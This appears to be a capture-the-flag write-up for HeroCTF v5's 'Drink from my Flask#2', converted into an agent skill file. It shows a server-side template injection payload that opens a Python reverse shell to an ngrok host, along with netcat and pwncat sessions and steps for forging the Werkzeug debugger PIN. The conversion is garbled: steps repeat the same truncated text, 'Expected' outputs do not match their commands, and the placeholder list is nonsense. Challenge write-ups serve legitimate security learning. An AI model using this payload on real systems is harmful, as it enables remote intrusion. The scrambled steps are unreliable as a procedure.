---
id: challenge-drink-from-my-flask-2-ae8078
name: Drink from my Flask#2
description: 25 solves / 475 points Difficulty: Hard Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆
category: web
triggers: [drink from my flask 2, jwt, heroctf v 5, drink, flask]
tools: [curl, netcat, python, file, dig]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-9e70a798ff56
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Drink from my Flask#2

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-9e70a798ff56.json` (`TECH-D8AC1615C7D3B00D`)
**Source validation:** `imported`

## When to use

- Drink from my Flask#2
- jwt
- HeroCTF V 5

## Steps

### 1. Enumeration

Remote Code Execute (RCE) via Server-Side Template Injection (SSTI) payload from "Drink from my Flask#1": (Writeup: https://siunam321.github.io/ctf/HeroCTF-v5/Web/Drink-from-my-Flask-1/) Setup a port forwarding service like Ngrok: Setup a nc listener: Send the reverse shell payload: I'm www-data! Now, let's enumerate the system! System users: System user: flaskdev Let's dig deeper into that user! In that user's home directory, it has flag.txt, reboot_flask.sh. reboot_flask.sh: This script will c

```bash
┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:19:07(HKT)]
└> nc -lnvp 4444
listening on [any] 4444 ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:13:16(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:15516 -> localhost:4444 [...] ... ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:28:03(HKT)] └> nc -lnvp 4444 listening on [any] 4444 ... connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 47154 www-data@flask:~/app$ whoami;hostname;id whoami;hostname;id www-data flask uid=33(www-data) gid=33(www-data) groups=33(www-d

### 2. Enumeration (command 2)

Remote Code Execute (RCE) via Server-Side Template Injection (SSTI) payload from "Drink from my Flask#1": (Writeup: https://siunam321.github.io/ctf/HeroCTF-v5/Web/Drink-from-my-Flask-1/) Setup a port forwarding service like Ngrok: Setup a nc listener: Send the reverse shell payload: I'm www-data! Now, let's enumerate the system! System users: System user: flaskdev Let's dig deeper into that user! In that user's home directory, it has flag.txt, reboot_flask.sh. reboot_flask.sh: This script will c Documented artifact: \{\{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen(\"python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\\\"0.tcp.ap.ngrok.io\\\",15516));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\\\"/bin/bash\\\")'\").read() \}\}

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:13:16(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:15516 -> localhost:4444 [...] ... ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:28:03(HKT)] └> nc -lnvp 4444 listening on [any] 4444 ... connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 47154 www-data@flask:~/app$ whoami;hostname;id whoami;hostname;id www-data flask uid=33(www-data) gid=33(www-data) groups=33(www-d

### 3. Enumeration (command 3)

Remote Code Execute (RCE) via Server-Side Template Injection (SSTI) payload from "Drink from my Flask#1": (Writeup: https://siunam321.github.io/ctf/HeroCTF-v5/Web/Drink-from-my-Flask-1/) Setup a port forwarding service like Ngrok: Setup a nc listener: Send the reverse shell payload: I'm www-data! Now, let's enumerate the system! System users: System user: flaskdev Let's dig deeper into that user! In that user's home directory, it has flag.txt, reboot_flask.sh. reboot_flask.sh: This script will c

```bash
if [ `ps -aux | grep -E ".*/usr/bin/python3 /var/www/dev/app.py" | wc -l` != "2" ]
then
    pkill python3 -U 1000
    /usr/bin/python3 /var/www/dev/app.py # This dev app is not exposed, it's ok to run it as myself
fi
```

**Expected:** ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:13:16(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:15516 -> localhost:4444 [...] ... ┌[siunam♥earth]-(~/ctf/HeroCTF-v5/System/Drink-from-my-Flask#2)-[2023.05.13|22:28:03(HKT)] └> nc -lnvp 4444 listening on [any] 4444 ... connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 47154 www-data@flask:~/app$ whoami;hostname;id whoami;hostname;id www-data flask uid=33(www-data) gid=33(www-data) groups=33(www-d

### 4. Exploitation

Then, I opened a ticket just to confirm the Werkzeug Debug Console is the right track or not: So, 100% sure it's about Werkzeug Debug Console PIN code bypass... Hmm... Let's read through the generating PIN code source code: Then, around reading through it... /var/www/config/urandom???? That makes a lot more sense why the symlink urandom file exists! The above modifiied private_bits not only getting the MAC address of the machine and machine ID, but also 16 bytes from /var/www/config/urandom! Now

```bash
(remote) www-data@flask:/var/www/app$
(local) pwncat$ download /usr/local/lib/python3.10/dist-packages/werkzeug/debug/__init__.py
```

**Expected:** (remote) www-data@flask:/var/www/app$ cd /var/www/config/ (remote) www-data@flask:/var/www/config$ mv urandom urandom.bak (remote) www-data@flask:/var/www/config$ vi urandom (remote) www-data@flask:/var/www/config$ cat urandom AAAAAAAAAAAAAAAA

### 5. Exploitation (command 2)

Then, I opened a ticket just to confirm the Werkzeug Debug Console is the right track or not: So, 100% sure it's about Werkzeug Debug Console PIN code bypass... Hmm... Let's read through the generating PIN code source code: Then, around reading through it... /var/www/config/urandom???? That makes a lot more sense why the symlink urandom file exists! The above modifiied private_bits not only getting the MAC address of the machine and machine ID, but also 16 bytes from /var/www/config/urandom! Now

```python
private_bits = [
        str(uuid.getnode()),
        get_machine_id(),
        open("/var/www/config/urandom", "rb").read(16) # ADDING EXTRA SECURITY TO PREVENT PIN FORGING
    ]
```

**Expected:** (remote) www-data@flask:/var/www/app$ cd /var/www/config/ (remote) www-data@flask:/var/www/config$ mv urandom urandom.bak (remote) www-data@flask:/var/www/config$ vi urandom (remote) www-data@flask:/var/www/config$ cat urandom AAAAAAAAAAAAAAAA

### 6. Exploitation (command 3)

Then, I opened a ticket just to confirm the Werkzeug Debug Console is the right track or not: So, 100% sure it's about Werkzeug Debug Console PIN code bypass... Hmm... Let's read through the generating PIN code source code: Then, around reading through it... /var/www/config/urandom???? That makes a lot more sense why the symlink urandom file exists! The above modifiied private_bits not only getting the MAC address of the machine and machine ID, but also 16 bytes from /var/www/config/urandom! Now

```python
private_bits = [
	'2482665383426',# str(uuid.getnode()),  /sys/class/net/ens33/address 
	# Machine Id: /etc/machine-id + /proc/sys/kernel/random/boot_id + /proc/self/cgroup
	'97752bf5a62a4e9588a4aa4ccf85660f',
	'AAAAAAAAAAAAAAAA'
]
```

**Expected:** (remote) www-data@flask:/var/www/app$ cd /var/www/config/ (remote) www-data@flask:/var/www/config$ mv urandom urandom.bak (remote) www-data@flask:/var/www/config$ vi urandom (remote) www-data@flask:/var/www/config$ cat urandom AAAAAAAAAAAAAAAA

## Placeholders to review

`HKT`, `ADDING`, `EXTRA`, `SECURITY`, `PREVENT`, `PIN`, `FORGING`, `AAAAAAAAAAAAAAAA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
